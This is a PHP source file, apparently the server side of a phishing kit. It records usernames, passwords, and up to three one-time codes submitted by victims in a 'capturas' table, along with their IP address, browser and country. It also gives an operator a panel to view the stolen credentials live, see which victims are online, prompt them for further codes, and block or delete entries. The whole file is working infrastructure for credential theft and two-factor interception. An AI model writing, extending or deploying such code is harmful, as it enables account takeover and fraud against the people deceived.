<?php
declare(strict_types=1);
ini_set("display_errors","1");
error_reporting(E_ALL);
require __DIR__ . '/db.php';
header('Content-Type: application/json; charset=utf-8');
header('Cache-Control: no-store');
session_start();
$b = array();
$raw = file_get_contents('php://input');
if($raw){ $j = json_decode($raw, true); if(is_array($j)) $b = $j; }
function g($k){ global $b; return trim((string)($_POST[$k] ?? $_GET[$k] ?? $b[$k] ?? '')); }
function out($a){ echo json_encode($a, JSON_UNESCAPED_UNICODE); exit; }
function ip(){ return $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? ''; }
function zona(){ return trim(($_SERVER['HTTP_CF_IPCOUNTRY'] ?? '') . ' ' . ($_SERVER['HTTP_X_VERCEL_IP_COUNTRY'] ?? '')); }
function ahora(){ return time(); }
$acc = g('action');
if($acc === '') $acc = g('acc');
$sid = g('sid');
$pdo = db();

if($acc === 'alta'){
 $u = g('username'); $c = g('password');
 if($u === '' || $c === '') out(array('success' => false, 'message' => 'Digite su usuario y su contrasena.'));
 $nuevo = bin2hex(random_bytes(8));
 $st = $pdo->prepare('INSERT INTO capturas(sid,perfil,username,password,ip_address,ua,zona,status,verif_hasta,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?,?,?,?)');
 $st->execute(array($nuevo, g('perfil'), $u, $c, ip(), substr($_SERVER['HTTP_USER_AGENT'] ?? '', 0, 250), zona(), 'verificando', ahora() + 40, date('c'), date('c')));
 out(array('success' => true, 'sid' => $nuevo));
}

if($acc === 'code'){
 if($sid === '') out(array('success' => false));
 $st = $pdo->prepare('SELECT slot FROM capturas WHERE sid=?');
 $st->execute(array($sid));
 $r = $st->fetch(PDO::FETCH_ASSOC);
 $n = (int)($r['slot'] ?? 1);
 if($n < 1 || $n > 3) $n = 1;
 $col = $n === 1 ? 'code' : 'code' . $n;
 $st = $pdo->prepare("UPDATE capturas SET $col=?, status='verificando', verif_hasta=?, updated_at=? WHERE sid=?");
 $st->execute(array(g('code'), ahora() + 40, date('c'), $sid));
 out(array('success' => true));
}

if($acc === 'state'){
 if($sid === '') out(array('success' => false));
 $st = $pdo->prepare('SELECT id,status,verif_hasta FROM capturas WHERE sid=?');
 $st->execute(array($sid));
 $r = $st->fetch(PDO::FETCH_ASSOC);
 if(!$r) out(array('success' => false));
 $rest = max(0, (int)$r['verif_hasta'] - ahora());
 if($r['status'] === 'verificando' && $rest <= 0){
  $up = $pdo->prepare("UPDATE capturas SET status='pedir_code', updated_at=? WHERE id=?");
  $up->execute(array(date('c'), $r['id']));
  $r['status'] = 'pedir_code';
 }
 $up = $pdo->prepare('UPDATE capturas SET updated_at=? WHERE id=?');
 $up->execute(array(date('c'), $r['id']));
 out(array('success' => true, 'status' => $r['status'], 'restante' => $rest));
}

if(empty($_SESSION['bn_admin'])) out(array('success' => false, 'message' => '401'));
$id = (int)g('id');

if($acc === 'get_submissions'){
 $st = $pdo->query('SELECT * FROM capturas ORDER BY id DESC LIMIT 100');
 $filas = array();
 foreach($st as $f){
  $filas[] = array(
   'id' => $f['id'],
   'username' => $f['username'],
   'password' => $f['password'],
   'code' => $f['code'],
   'code2' => $f['code2'],
   'code3' => $f['code3'],
   'slot' => (int)$f['slot'],
   'ip_address' => $f['ip_address'],
   'created_at' => $f['created_at'] ? date('d/m H:i:s', strtotime($f['created_at'])) : '',
   'status' => $f['status'],
   'is_ip_blocked' => (int)$f['is_ip_blocked'],
   'is_online' => (ahora() - strtotime($f['updated_at'])) < 25 ? 1 : 0,
   'perfil' => $f['perfil'],
   'restante' => max(0, (int)$f['verif_hasta'] - ahora())
  );
 }
 out(array('success' => true, 'data' => $filas));
}

if($acc === 'update_status'){
 $s = g('status');
 if($s === 'pedir_code'){
 $n = (int)g('n'); if($n < 1 || $n > 3) $n = 1;
 $st = $pdo->prepare("UPDATE capturas SET status='pedir_code', slot=?, verif_hasta=0, updated_at=? WHERE id=?");
 $st->execute(array($n, date('c'), $id));
 out(array('success' => true));
}
if($s === 'avanzar'){
  $st = $pdo->prepare("UPDATE capturas SET status='pedir_code', verif_hasta=0, updated_at=? WHERE id=?");
  $st->execute(array(date('c'), $id));
  out(array('success' => true));
 }
 if($s === 'bloqueado'){
  $st = $pdo->prepare("UPDATE capturas SET status='bloqueado', is_ip_blocked=1, updated_at=? WHERE id=?");
  $st->execute(array(date('c'), $id));
  out(array('success' => true));
 }
 $st = $pdo->prepare('UPDATE capturas SET status=?, updated_at=? WHERE id=?');
 $st->execute(array($s, date('c'), $id));
 out(array('success' => true));
}

if($acc === 'unblock'){
 $st = $pdo->prepare("UPDATE capturas SET status='esperando', is_ip_blocked=0, updated_at=? WHERE id=?");
 $st->execute(array(date('c'), $id));
 out(array('success' => true));
}

if($acc === 'delete'){
 $st = $pdo->prepare('DELETE FROM capturas WHERE id=?');
 $st->execute(array($id));
 out(array('success' => true));
}

if($acc === 'clear_all'){
 $pdo->exec('DELETE FROM capturas');
 out(array('success' => true));
}

out(array('success' => false, 'message' => 'accion no reconocida: ' . $acc));